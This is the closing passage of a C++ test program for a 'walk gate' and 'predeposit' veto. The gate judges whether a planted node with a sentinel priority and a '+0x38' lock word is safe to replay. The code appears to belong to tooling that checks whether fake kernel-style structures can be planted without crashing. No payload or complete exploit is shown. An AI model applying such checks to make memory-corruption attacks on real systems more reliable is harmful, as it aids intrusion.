        assert(std::strcmp(plus38_readability(kLock, 0, 0).why,
                           "plus38-no-range") == 0);

        std::size_t gate_calls = 0;
        const auto counted_gate = [&gate_calls](const GateIn &in) {
            gate_calls++;
            return walk_gate(in);
        };

        /* (D1) clean sentinel plant, +0x38 OUTSIDE the owned extent: the
         * replay comes back SAFE (invisible class), so the contract must flip
         * it. Main phase => the veto stands on BOTH baseline words. */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.task_prio = 139;
            in.node_lock = kPage - 8; /* foreign-but-plausible VA */
            Verdict v = counted_gate(in);
            std::printf("\nplus38 (outside owned): replay-flip=%s "
                        "field=%s why=%s -> %s\n",
                        v.safe ? "SAFE (BAD)" : "UNSAFE (ok)",
                        v.field ? v.field : "-",
                        v.why ? v.why : "-",
                        predeposit_prio_veto(v, in.node_prio) ? "VETO (ok)"
                                                              : "proceed (BAD)");
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "owner+0x38") == 0);
            assert(v.src != nullptr && std::strcmp(v.src, "prewalk") == 0);
            assert(v.why != nullptr &&
                   std::strcmp(v.why, "plus38-outside-owned") == 0);
            assert(v.phase == WalkPhase::Main);
            assert(v.va == kNode + kWLock && v.val == kPage - 8);
            assert(predeposit_prio_baseline(in.node_prio));
            assert(predeposit_prio_veto(v, in.node_prio)); /* stands */
            assert(predeposit_prio_veto(v, kPredepositTemplatePrio)); /* template too */
        }

        /* (D2) zero +0x38 word: fail closed (plus38-null). */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.node_lock = 0;
            Verdict v = counted_gate(in);
            assert(!v.safe);
            assert(v.field != nullptr &&
                   std::strcmp(v.field, "owner+0x38") == 0);
            assert(v.why != nullptr &&
                   std::strcmp(v.why, "plus38-null") == 0);
        }

        /* (D3) ADDITIVE ONLY: an already-unsafe replay keeps its own finding -
         * the upgrade fires on SAFE walks only (the pass7.4 rule). S9 shape
         * (node_prio=200 > task_prio => leftmost insert => the wake closure)
         * PLUS a bad +0x38: the finding stays the wake closure, not owner+0x38. */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 200;
            in.task_prio = 121;
            in.node_lock = kPage - 8;
            Verdict v = counted_gate(in);
            std::printf("plus38 (additive rule): field=%s phase=%s\n",
                        v.field ? v.field : "-",
                        v.phase == WalkPhase::WakeContinuation ? "wake"
                                                               : "main");
            assert(!v.safe);
            assert(v.phase == WalkPhase::WakeContinuation);
            assert(v.field == nullptr ||
                   std::strcmp(v.field, "owner+0x38") != 0);
        }

        /* (D4) coherent + inside-extent + sentinel: unchanged SAFE, no
         * regression under the new guard (the B2 contract re-pinned). */
        {
            GateIn in = fill_gate(0);
            in.node_prio = 0xFFFFFFFFu;
            in.task_prio = 139;
            Verdict v = counted_gate(in);
            std::printf("plus38 (healthy plant): %s\n",
                        v.safe ? "SAFE (ok)" : "UNSAFE (BAD)");
            assert(v.safe);
            assert(!predeposit_prio_veto(v, in.node_prio));
        }

        /* (D5) the seam ran once per end-to-end vector. */
        assert(gate_calls == 4);
        std::printf("plus38 gate seam calls = %zu\n", gate_calls);
    }

    std::printf("\nALL WALK-REPLAY CHECKS PASSED\n");
    return 0;
}
